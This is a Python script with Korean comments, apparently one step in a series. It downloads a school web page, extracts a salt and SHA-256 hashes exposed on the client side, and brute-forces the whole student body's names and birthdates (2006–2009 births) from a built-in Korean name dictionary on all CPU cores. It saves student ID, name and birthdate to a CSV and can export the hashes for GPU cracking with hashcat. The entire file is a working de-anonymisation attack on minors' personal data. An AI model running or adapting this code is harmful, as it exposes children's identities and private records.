"""
5_crack_all.py  - 전교생 PII 전체 복원 시도 (멀티코어)
비파괴: 페이지 GET 1회 후 전부 로컬 계산. 서버 영향 0.

전략(아는 거 없음 가정):
  이름후보 × 생일후보 를 학생별로 brute. CPU 전 코어 사용.
  복원되는 건 "사전에 든 이름"만 → 100% 원하면 --wordlist 로 큰 사전 투입 or GPU.

사용:
  python3 5_crack_all.py                  # 내장 대형사전, 전 코어
  python3 5_crack_all.py --years 2006 2009
  python3 5_crack_all.py --wordlist names.txt   # 외부 이름사전(한 줄 1이름)
  python3 5_crack_all.py --hashcat out.txt      # GPU용 파일만 추출(계산X)

출력: cracked_all.csv (학번,이름,생년월일)
"""
import sys
import csv
import time
import hashlib
import argparse
import multiprocessing as mp
from common import fetch, extract_client_data, TARGET

# ---------- 내장 이름 사전 ----------
SUR = list("김이박최정강조윤장임한오서신권황안송류전홍고문양손배백허유남심노하곽성차주우구민진지엄채원천방공현함변염여추도소석선설마길주연위표명기반라왕금옥육인맹제모장")
GIVEN = (
 # 2006~2009년생 인기/빈출 이름 (남녀)
 "민준 서준 예준 도윤 시우 주원 하준 지호 지후 준우 준서 건우 현우 우진 선우 서진 민재 현준 연우 유준 "
 "정우 승우 승현 준혁 은우 지훈 도현 민성 시윤 재윤 동현 성민 지환 태윤 민규 준영 승민 윤호 시현 "
 "재현 지원 현서 윤재 정민 태경 시온 준수 영준 동욱 상현 준호 민호 형준 재훈 도훈 우빈 지성 "
 "성준 현수 진우 재원 태현 시준 윤성 민혁 정훈 동현 승호 재준 성현 우성 지운 한결 다온 하람 새론 "
 "서연 서윤 지우 서현 민서 하은 하윤 윤서 지유 지민 채원 수아 지아 지윤 은서 다은 예은 수빈 소율 "
 "예린 예원 지원 채은 유나 서영 은채 예진 수민 지안 시연 예나 유진 수연 윤아 하린 다인 소연 지수 "
 "민지 가은 다연 채윤 시은 윤지 예지 서아 하진 지율 나윤 다윤 예서 소민 채아 유진 은우 가현 다현 "
 "혜원 지현 수현 예빈 채린 서은 하늘 보민 소은 지효 민경 아윤 라온 한별 나은 다온 서율 시아 유민 "
 "주아 하영 채영 은비 예솔 다솜 보영 세아 서희 민주 가람 나래 빛나 슬기 아름 별이 솔이 봄이"
).split()


def build_names(wordlist):
    if wordlist:
        with open(wordlist, encoding="utf-8") as f:
            names = [ln.strip() for ln in f if ln.strip()]
        return names
    seen, out = set(), []
    for s in SUR:
        for g in GIVEN:
            nm = s + g
            if nm not in seen:
                seen.add(nm)
                out.append(nm)
    return out


def make_dobs(y0, y1):
    return [f"{y}{m:02d}{d:02d}" for y in range(y0, y1 + 1)
            for m in range(1, 13) for d in range(1, 32)]


# worker 전역 (fork 로 상속)
_NAMES = _DOBS = _SALT = None


def _init(names, dobs, salt):
    global _NAMES, _DOBS, _SALT
    _NAMES, _DOBS, _SALT = names, dobs, salt


def _crack_one(item):
    key, target = item
    suf = "|" + _SALT
    for nm in _NAMES:
        pre = key + "|" + nm + "|"
        for dob in _DOBS:
            if hashlib.sha256((pre + dob + suf).encode()).hexdigest() == target:
                return (key, nm, dob)
    return (key, None, None)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--years", nargs=2, type=int, default=[2006, 2009])
    ap.add_argument("--wordlist")
    ap.add_argument("--hashcat")
    ap.add_argument("--procs", type=int, default=mp.cpu_count())
    a = ap.parse_args()

    _, _, html = fetch(TARGET)
    data = extract_client_data(html)
    salt, hashes = data["salt"], data["hashes"]
    if not salt or not hashes:
        print("솔트/해시 클라에 없음 → 이미 막힘. 종료.")
        return

    # GPU용 추출 모드 (계산 안 함)
    if a.hashcat:
        with open(a.hashcat, "w", encoding="utf-8") as f:
            for k, v in hashes.items():
                f.write(f"{v}\n")
        print(f"{len(hashes)}개 해시 -> {a.hashcat}")
        print(f"솔트: {salt}  | 평문 포맷: 학번|이름|생일8|{salt}")
        print("hashcat 예: hashcat -m 1400 -a 3 ... (마스크는 직접 구성)")
        return

    names = build_names(a.wordlist)
    dobs = make_dobs(a.years[0], a.years[1])
    total = len(hashes)
    combos = len(names) * len(dobs)
    print(f"대상 {total}명 | 이름 {len(names):,} × 생일 {len(dobs):,} = 학생당 {combos:,} 조합")
    print(f"최대 해시 {total*combos:,} | 코어 {a.procs}")
    print("-" * 60)

    t0 = time.time()
    cracked = []
    with mp.Pool(a.procs, initializer=_init, initargs=(names, dobs, salt)) as pool:
        done = 0
        for key, nm, dob in pool.imap_unordered(_crack_one, list(hashes.items())):
            done += 1
            if nm:
                cracked.append((key, nm, dob))
                print(f"  [{len(cracked):3d}] {key:9s} {nm}  {dob[:4]}-{dob[4:6]}-{dob[6:]}")
            if done % 20 == 0:
                el = time.time() - t0
                print(f"   ...진행 {done}/{total}  복원 {len(cracked)}  {el:.0f}s", file=sys.stderr)

    dt = time.time() - t0
    with open("cracked_all.csv", "w", newline="", encoding="utf-8-sig") as f:
        w = csv.writer(f)
        w.writerow(["학번", "이름", "생년월일"])
        for key, nm, dob in sorted(cracked):
            w.writerow([key, nm, dob])

    print("-" * 60)
    print(f"복원 {len(cracked)}/{total}명 ({len(cracked)/total*100:.0f}%) | {dt:.0f}s")
    print(f"-> cracked_all.csv 저장")
    miss = total - len(cracked)
    if miss:
        print(f"미복원 {miss}명 = 내장사전에 이름 없음. --wordlist 큰사전 or --hashcat(GPU)로 100% 가능.")


if __name__ == "__main__":
    main()
